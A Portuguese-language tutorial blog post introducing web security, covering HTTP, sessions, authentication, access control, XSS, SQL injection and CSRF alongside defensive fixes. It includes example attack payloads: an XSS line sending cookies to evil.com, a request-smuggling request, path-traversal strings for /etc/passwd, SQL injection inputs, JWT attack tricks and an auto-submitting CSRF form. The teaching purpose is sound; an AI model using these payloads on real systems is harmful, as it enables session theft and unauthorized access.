---
locale: pt
sourceSlug: web
sourceHash: a41f9e47bea0228f4aef19679d26f56218015bc466ee817776015c5d5c201bf0
title: Segurança Web, do Zero
description: Um agradecimento ao meu professor de segurança e um guia para quem está começando.
publishedAt: 2026-12-22
draft: false
featured: false
tags: [security, web, penetration testing]
---

#### Introdução

Para começar, esse texto é um agradecimento ao meu professor de segurança. Web é um assunto difícil de pegar do zero, porque tem muita coisa acontecendo no navegador e no protocolo que a gente usa todo dia sem nunca parar pra olhar. Se você tá começando agora, fica tranquilo que uma coisa vai puxando a outra.

---

#### Conceitos Chave

**Vulnerabilidade**: Um bug que quebra uma garantia de segurança e permite a um atacante fazer algo malicioso.

**Exploit**: Os passos ou o código que se aproveitam de uma vulnerabilidade para obter uma vantagem concreta.

**Tríade CIA**: Confidencialidade, integridade e disponibilidade, as três garantias que uma vulnerabilidade pode quebrar.

**Cookie**: Valor que o servidor entrega ao navegador e que volta automaticamente nas próximas requisições.

**Token de Sessão**: Identificador que prova a posse de uma sessão. Quem o tem é tratado como o dono dela.

**Same-Origin Policy**: Regras do navegador que impedem uma origem (esquema, host e porta) de ler os dados de outra.

**IDOR**: Falha em que o servidor entrega um objeto pelo identificador sem conferir se ele pertence a quem pediu.

**XSS**: Injeção em que o navegador da vítima executa como código um dado que deveria ser só dado.

**SQL Injection**: Injeção em que a entrada do usuário vira parte da consulta ao banco de dados.

**CSRF**: Ataque em que o navegador da vítima autenticada envia uma requisição que ela não quis fazer.

## O Início

Antes de sair quebrando qualquer coisa, tem uma pergunta que parece boba: o que é um sistema seguro? "Seguro" sozinho não quer dizer muito, a resposta é sempre _seguro contra o quê?_ O foco aqui são as falhas do próprio software, e o resto do vocabulário (vulnerabilidade, exploit, CIA) está ali em cima. Com isso na mão, já dá pra começar.

## A Base de Tudo

Toda falha que vem depois mora em cima do HTTP, então vale entender ele primeiro. É uma conversa de pergunta e resposta, em texto, com um detalhe que muda tudo: ele **não lembra de nada**. Cada requisição chega como se fosse a primeira.

### A Mensagem

- 2.1.1: Uma requisição tem uma linha com método, caminho e versão, depois os cabeçalhos, uma linha em branco e, às vezes, um corpo.

```http
POST /login.php HTTP/1.1
Host: vulnbank.com.br
Content-Type: application/x-www-form-urlencoded
Content-Length: 22

login=hfa&senha=112233
```

```http
HTTP/1.1 200 OK
Set-Cookie: PHPSESSID=d78b6f30225cdc811adfe8d4e7c9fd34
Content-Length: 15

Bem-vindo, HFA!
```

- 2.1.2: A partir daí o navegador devolve esse valor sozinho, em `Cookie: PHPSESSID=...`. É assim que o servidor "lembra" de você.
- 2.1.3: `GET` não deveria mudar nada no servidor. `POST`, `PUT` e `DELETE` mudam, sendo que repetir um `PUT` ou um `DELETE` não altera o resultado. Uma transferência feita com `GET` é pedir pra dar problema.
- 2.1.4: Nas respostas, `401` é "não sei quem você é" e `403` é "sei quem você é, e não pode".
- 2.1.5: No redirecionamento, `301`, `302` e `303` fazem o navegador trocar `POST` por `GET`, enquanto `307` e `308` mantêm método e corpo.

### O Que Vem do Cliente

- 2.2.1: Tudo pode ser mentira, inclusive cabeçalhos. `Host` pode envenenar um link de redefinição de senha, `Referer` pode sumir ou ser forjado e `X-Forwarded-For` aceita o IP que você escrever. Um proxy como o `Burp Suite` deixa isso bem claro.
- 2.2.2: Uma URL nem sempre é lida do mesmo jeito. O padrão que os navegadores seguem e o usado por muitos servidores não concordam em todas as entradas, e a codificação pode vir em várias camadas. Por isso blocklist de URL é tão difícil de acertar.
- 2.2.3: O tamanho do corpo pode vir do `Content-Length` ou do `Transfer-Encoding`. Se o proxy e o servidor discordam sobre qual vale, os bytes que sobram viram o começo da requisição de outra pessoa. Isso é `Request Smuggling`, e a conexão reaproveitada é o que torna possível.
- 2.2.4: A briga entre `Content-Length` e `Transfer-Encoding` tem três sabores: `CL.TE`, `TE.CL` e `TE.TE`, em que um dos lados é enganado por um cabeçalho ofuscado. `HTTP/2` acaba com a ambiguidade, mas ela volta se o proxy traduz a requisição para HTTP/1.1 no caminho.
- 2.2.5: Um valor seu que vai parar num cabeçalho sem filtrar `CR` e `LF` permite criar cabeçalhos e até um corpo de resposta novo. Isso é `Header Injection`.

```http
POST / HTTP/1.1
Host: vitima.example
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

Se o proxy acredita no `Content-Length` e o servidor no `Transfer-Encoding`, o `G` fica sobrando e gruda no começo da próxima requisição.

### As Fronteiras do Navegador

- 2.3.1: A `Same-Origin Policy` impede que uma origem leia os dados de outra.
- 2.3.2: O `CORS` é o jeito oficial de afrouxar isso, deixando uma origem específica ler a resposta. Numa requisição simples ele não impede o envio, só a leitura. E um servidor que reflete qualquer `Origin` com credenciais, na prática, desligou a proteção.
- 2.3.3: O `CSP` limita de onde scripts podem vir, mas perde boa parte da força com `'unsafe-inline'` ou hosts permissivos demais.
- 2.3.4: Origem é a tripla `(esquema, host, porta)`. `http` e `https` são origens diferentes, o caminho não conta, e navegar outra janela é permitido mesmo sem poder ler.
- 2.3.5: Para duas origens conversarem existe o `postMessage`, mas quem recebe precisa comparar `event.origin` por igualdade. Um `indexOf(".example.com")` aceita `www.example.com.atacante.com`.
- 2.3.6: No `CORS`, `PUT`, `DELETE`, JSON ou um cabeçalho próprio disparam antes um `OPTIONS` de `preflight`. Aceitar `Origin: null` é perigoso, porque um iframe em sandbox produz esse valor.
- 2.3.7: Numa `CSP`, olhe também se falta `base-uri` ou `object-src`, e se algum host liberado tem um endpoint `JSONP`, que executa o que você pedir. `nonce` por resposta é bem melhor que `'unsafe-inline'`.

## Quem é Você?

A aplicação precisa saber quem está do outro lado e o que essa pessoa pode fazer. Parecem a mesma pergunta, mas não são.

### Sessão

- 3.1.1: O token de sessão não prova quem você é, só que você **tem** o token. Se alguém rouba ou adivinha, pro servidor essa pessoa é você. Por isso ele sai de um gerador criptograficamente seguro, com pelo menos 128 bits. Dados do usuário em Base64, números em sequência ou o horário não servem.
- 3.1.2: Os atributos do cookie fecham portas específicas: `Secure` só deixa ele viajar em HTTPS, `HttpOnly` esconde ele do JavaScript, `SameSite` controla o envio a partir de outros sites e `Domain` libera ele pros subdomínios. O `Path` não isola nada.
- 3.1.3: Em `Session Fixation` o atacante não rouba seu token, ele te dá um. Você faz login, o site não troca o identificador e pronto, ele está logado como você. A correção é uma linha:

```php
if (senha_confere($login, $senha)) {
    session_start();
    session_regenerate_id(); // o ID de antes do login deixa de valer
    $_SESSION['autenticado'] = true;
}
```
- 3.1.4: `Secure` e `HttpOnly` protegem contra leitura, não contra sobrescrita. Um subdomínio comprometido pode plantar um cookie com o mesmo nome, o `Cookie Tossing`. O prefixo `__Host-` fecha isso, exigindo `Secure`, `Path=/` e nenhum `Domain`.
- 3.1.5: Trocar a senha também deve derrubar as outras sessões, senão quem já estava dentro continua lá.

### Autenticação

- 3.2.1: Se o site reage diferente pra um usuário que existe e um que não existe, ele está entregando a lista de usuários. Vale pra mensagem de erro, bloqueio, CAPTCHA e até tempo de resposta, quando o hash da senha só é calculado se o usuário existir.
- 3.2.2: Força bruta pode ser muitas senhas num login só, ou uma senha comum em muitos logins, o `Password Spraying`, que passa por baixo do bloqueio de conta. Limite preso só à sessão não vale nada, é só jogar o cookie fora.
- 3.2.3: `MFA` não torna a senha mais difícil de adivinhar, ele diminui o estrago quando adivinham. E quem confere o segundo fator é o servidor, em toda rota autenticada.
- 3.2.4: Senha se guarda com `bcrypt` ou `Argon2` e um sal por usuário. Logout tem que matar a sessão no servidor. Token de recuperação é de uso único, expira rápido e é amarrado ao usuário.
- 3.2.5: Com `JWT`, o token só vale o quanto vale a verificação: sem conferir assinatura e algoritmo, qualquer um escreve que é admin. No `OAuth`, o ponto sensível é o destino do redirecionamento.
- 3.2.6: Se o código do MFA tem 6 dígitos e não há limite de tentativas, é só força bruta. E se a resposta diz `"success": false`, mudar pra `true` no proxy não pode adiantar nada.
- 3.2.7: Se o link de redefinição é montado com o `Host` da requisição, o atacante pede a troca pela vítima e ela recebe um token válido apontando pro site dele.
- 3.2.8: Nos ataques a `JWT`, vale testar `alg: none`, a troca de `RS256` por `HS256` usando a chave pública como segredo, segredo fraco e o campo `kid` usado num caminho ou consulta sem filtro.
- 3.2.9: No `OAuth`, um `redirect_uri` validado por prefixo entrega o código pro atacante, e a falta do `state` abre um CSRF no próprio login.

## Controle de Acesso

- 3.3.1: Você está logado e a URL mostra o ID da sua nota. E se trocar o número? Se vier a nota de outra pessoa, isso é `IDOR`. O bug é uma comparação que não existe:

```python
@app.route("/notas/<id>")
def ver_nota(id):
    nota = db.query("SELECT * FROM notas WHERE id = ?", id)
    if nota.aluno_id != session["user_id"] and not is_admin(session):
        abort(403)  # sem essa checagem, qualquer ID serve
    return render(nota)
```

- 3.3.2: Trocar o número por um UUID só dificulta o chute. E a falha vale pra ler, editar e apagar.
- 3.3.3: Pior ainda é quando um formulário aceita qualquer campo e você manda `role=admin`. O mesmo vale pra uma rota administrativa que a interface só esconde.
- 3.3.4: Quando o usuário mexe no caminho de um arquivo, aparece o `Path Traversal`, com coisas como `../../etc/passwd`. Se esse caminho vai pra um `include`, é `Local File Inclusion`.
- 3.3.5: Confira cada identificador da requisição. Dá pra checar o `order_id` direitinho e esquecer o `invoice_id` que vai junto.
- 3.3.6: Outros furos comuns: proteger `GET /admin/users` e esquecer o `POST`, ou checar o papel no primeiro passo de um fluxo e não no último.
- 3.3.7: Filtro que apaga `../` uma vez só é enganado por `....//`, e codificar em `%2e%2e%2f` (ou duas vezes) também passa. O certo é resolver o caminho final e **depois** conferir se ele continua dentro da pasta permitida.
- 3.3.8: De `Local File Inclusion` dá pra chegar em execução de código: o atacante manda PHP no `User-Agent`, isso vai parar no log, e ele faz o `include` do log.

## Quebrando a Aplicação

Aqui fica interessante. As três falhas a seguir nascem de confiança no lugar errado, ou de misturar dado com comando.

### XSS

- 4.1.1: Você busca por um termo e a página responde "você buscou por: ...". Se buscar por `<b>teste</b>` e aparecer em negrito, o site não está separando dado de código. Daí pra isto é um passo:

```html
<script>window.location="https://evil.com/a.php?c="+document.cookie</script>
```

- 4.1.2: Pode ser `Refletido` (vai num link que a vítima precisa clicar), `Persistido` (fica salvo e pega todo mundo que abrir a página) ou `DOM-based` (o JavaScript da página lê algo como a URL e escreve num lugar perigoso). No último, se o payload fica depois do `#`, o servidor nem chega a ver.
- 4.1.3: A defesa depende do contexto. Corpo HTML, atributo, string JavaScript e URL pedem codificações diferentes, aplicadas na **saída**. Filtro feito com regex não reproduz o parser do navegador, e até um sanitizador pode cair em `Mutation XSS`, quando o navegador reescreve algo que parecia seguro.
- 4.1.4: O problema não é a caixa de alerta. `HttpOnly` impede ler o cookie, mas o script continua fazendo requisições como a vítima.

- 4.1.5: Na prática, o payload muda com o lugar onde você cai:

```text
corpo HTML    <img src=x onerror=alert(1)>
atributo      " onmouseover="alert(1)
string JS     ";alert(1);//
URL (href)    javascript:alert(1)
```

- 4.1.6: Pra testar, mande uma marca única com `<>'"` e veja o que volta sem codificar e em qual contexto. No DOM-based, siga o dado no JavaScript, da fonte (`location.hash`, `postMessage`) até o destino (`innerHTML`, `eval`).

```
Detalhe engraçado: o worm do Samy Kamkar, um XSS persistido num perfil do MySpace, se espalhou pra mais de um milhão de perfis em cerca de um dia.
```

### SQL Injection

- 4.2.1: Se a consulta de login é montada colando texto, digitar `administrator'--` como usuário fecha a string e comenta a checagem de senha:

```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = ''
```

- 4.2.2: Com `UNION` dá pra puxar outra tabela. Primeiro se descobre o número de colunas (com `ORDER BY` ou uma lista de `NULL`), depois qual delas aceita texto.
- 4.2.3: Sem resultado na tela, resta o `Blind`: perguntar um caractere por vez e observar o comportamento ou o tempo de resposta.
- 4.2.4: A correção são consultas parametrizadas. Elas protegem valores, então nome de tabela, de coluna ou `ORDER BY` precisam de uma lista fechada de opções. E ORM não salva se receber pedaço de consulta cru.
- 4.2.5: A entrada não vem só de formulário: cabeçalhos, cookies e `ORDER BY` também chegam no banco. No `Second-Order`, o dado é salvo com segurança e só quebra quando outra parte do sistema o cola numa consulta.
- 4.2.6: No blind por tempo, a pergunta vira atraso, como `' AND SLEEP(5)--` no MySQL. E o `information_schema` entrega os nomes das tabelas e colunas.

### CSRF

- 4.3.1: Você está logado no banco e abre um site malicioso em outra aba. Ele envia isto, o navegador anexa seu cookie e o banco acha que foi você:

```html
<form action="https://banco.com/transferir" method="POST">
  <input type="hidden" name="destino" value="atacante">
  <input type="hidden" name="valor" value="100">
</form>
<script>document.forms[0].submit()</script>
```

- 4.3.2: A correção é um `token anti-CSRF`, imprevisível, amarrado à sessão e conferido no servidor. `SameSite=Lax` fecha muitos casos, mas um `GET` que muda estado continua alcançável por navegação.
- 4.3.3: Se a aplicação tiver XSS, o token cai junto, porque o script lê ele direto da página.
- 4.3.4: O token precisa ser conferido de verdade. Os erros clássicos são aceitar a requisição sem o campo, ou aceitar um token válido de qualquer sessão, inclusive a do atacante.
- 4.3.5: `Lax` é padrão no Chrome, mas não em todo navegador. E exigir JSON não basta se o servidor aceitar o mesmo corpo como `text/plain`, que um formulário consegue enviar.
- 4.3.6: Existe até `Login CSRF`, em que a vítima é logada na conta do atacante e digita os próprios dados lá.
- 4.3.7: Pra não esquecer: no XSS o navegador confia no servidor, no CSRF o servidor confia no navegador.

## Conclusão

Se tem uma coisa que liga tudo isso é que quase nada aqui é mágica. É o navegador fazendo o que sempre faz, ou o servidor acreditando em algo que não devia. Depois que você entende como funciona, o ataque passa a fazer sentido, e a defesa também. Então quebre coisas que são suas, conserte, confira se o conserto aguenta e só teste o que você tem autorização pra testar.

> "Se eu vi mais longe, foi por estar sobre ombros de gigantes."
>
> — Isaac Newton

---

## Recursos e Referências:

- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- _The Web Application Hacker's Handbook_, 2ª edição, de Stuttard e Pinto

#### Recursos Extras para os Curiosos

- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)
- [HTTP Request Smuggling (PortSwigger)](https://portswigger.net/web-security/request-smuggling)
- [O código do worm do Samy](https://samy.pl/myspace/tech.html)
